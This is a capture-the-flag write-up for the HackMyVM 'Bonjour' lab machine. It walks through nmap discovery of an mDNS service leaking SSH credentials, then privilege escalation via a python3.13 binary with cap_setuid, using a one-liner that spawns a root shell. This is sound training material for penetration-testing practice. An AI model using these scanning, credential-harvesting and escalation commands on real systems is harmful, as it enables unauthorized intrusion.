# Bonjour - HackMyVM Writeup

**Platform:** HackMyVM
**Target OS:** Debian 13 (kernel 6.12.74)
**Attacker:** EndeavourOS, VirtualBox host-only network

---

## recon

host discovery on the host-only subnet:
```bash
nmap -sC 172.16.63.1/24
```
only one live host besides the gateway, `172.16.63.128`.

full tcp port sweep:
```bash
sudo nmap -p- -T4 172.16.63.128
```
```
22/tcp open  ssh
```
only ssh. no web, nothing obvious to poke at.

version scan:
```bash
sudo nmap -sC -sV -p 22 172.16.63.128
```
```
22/tcp open  ssh  OpenSSH 10.0p2 Debian 7+deb13u2
```
fresh openssh, no known auth bypass cves to chase there. with only one tcp port open the box's own name ended up being the real lead. "Bonjour" is apple's branding for mdns/dns-sd (zeroconf), same protocol avahi implements on linux, and it runs on udp 5353, invisible to a tcp only scan.

```bash
sudo nmap -sU -p5353 172.16.63.128
```
```
5353/udp open  zeroconf
```
confirmed. queried it directly with the nse script built for exactly this:
```bash
sudo nmap -sU -p5353 --script=dns-service-discovery 172.16.63.128
```
```
| dns-service-discovery:
|   22/tcp ssh:
|     ipv4: 172.16.63.128
|     name: debian SSH
|     hostname: debian
|     TXT:
|_      username=user password=Aroipo902!
```
creds leaked straight in the mdns txt record advertising the ssh service.

---

## foothold

```bash
ssh user@172.16.63.128
# password: Aroipo902!
```
straight in as user.

```bash
cat user.txt
```
contents were a 64 char hex string, this is just the box's flag format (hash style flag), not an encrypted message. i initially treated it like a cipher and tried decoding it, even chased a "turning grille" theory on dcode for a bit. wasnt anything, just submit it as is.

`sudo -l` confirmed user has zero sudo rights.

---

## privesc, dead ends first

the box's theme (avahi/mdns) made it feel like it wanted the same mechanism reused for privesc, so i chased a few theme consistent leads before finding the real one:

- **avahi service file perms** (`/etc/avahi/services/*.service`), root owned, not writable by user. dead end.
- **`avahi-browse -a -r -t`**, only showed the same ssh.service entry i already had. no new leak.
- **polkit/dbus rules** around avahi, checked for a permissive rule that would let user trigger something privileged via dbus. nothing usable.
- **`/etc/avahi/hosts`** and `avahi-daemon.conf`, read through both, nothing exploitable.

none of it panned out, but worth keeping in the writeup since the box genuinely looked like it wanted me to stay in the avahi theme for privesc too. turned out to be a red herring.

## privesc, the actual vector

ran the standard checks:
```bash
find / -perm -4000 -type f 2>/dev/null   # suid
find / -perm -2000 -type f 2>/dev/null   # sgid
getcap -r / 2>/dev/null                  # capabilities
```
`getcap` came back as command not found. instead of assuming it wasnt installed i checked whether it just wasnt on `$PATH` (admin only binaries in `/sbin` often arent in a regular user's path):
```bash
ls /sbin /usr/sbin | grep -i getcap
/sbin/getcap -r / 2>/dev/null
```
```
/usr/bin/python3.13 cap_setuid=ep
```
found it. python3.13 carries the `cap_setuid` capability in its effective and permitted sets.

what that actually means: posix capabilities split root's powers into around 40 fine grained bits instead of all or nothing suid. `cap_setuid` specifically lets you call `setuid()` to any uid, including 0. handing that to a general purpose interpreter like python is basically the same as giving it full suid root, since the interpreter can run whatever code you want.

### exploit
```bash
/usr/bin/python3.13 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
root shell.
```bash
cat /root/root.txt
```
**root flag captured.**

---

## full chain summary

| stage | vector |
|---|---|
| recon lead | box name ("Bonjour") pointed straight at mdns/zeroconf on udp 5353, missed by a tcp only scan |
| foothold | creds leaked in an mdns txt record via `dns-service-discovery` nse script |
| privesc dead ends | avahi service file perms, avahi-browse re-enum, polkit/dbus rules, all clean |
| privesc (actual) | python3.13 had `cap_setuid=ep`, found via getcap which wasnt on $PATH but was sitting in `/sbin` |
| root | `os.setuid(0)` from inside python, spawn a root shell |

## lessons learned

- udp is easy to miss entirely if you only run default tcp scans. a themed box name pointing at a specific protocol is a strong signal to go check that port explicitly.
- a box's theme carrying over from foothold to privesc happens a lot, worth checking first, but not guaranteed. know when to drop a themed dead end (avahi/polkit here) and go back to the generic checklist (suid/sgid/capabilities/cron).
- "command not found" doesnt always mean "not installed". check $PATH and look directly in `/sbin` and `/usr/sbin` before ruling a tool out, admin tools often just arent in a regular user's default path.
- `cap_setuid` on a general purpose interpreter (python/perl/ruby/node) is basically a suid root shell. capabilities are only actually safer than suid when applied narrowly to a purpose built binary.
- dont over interpret a flag's format as a cipher to crack. a long hex string is usually just the flag, not something to decode.
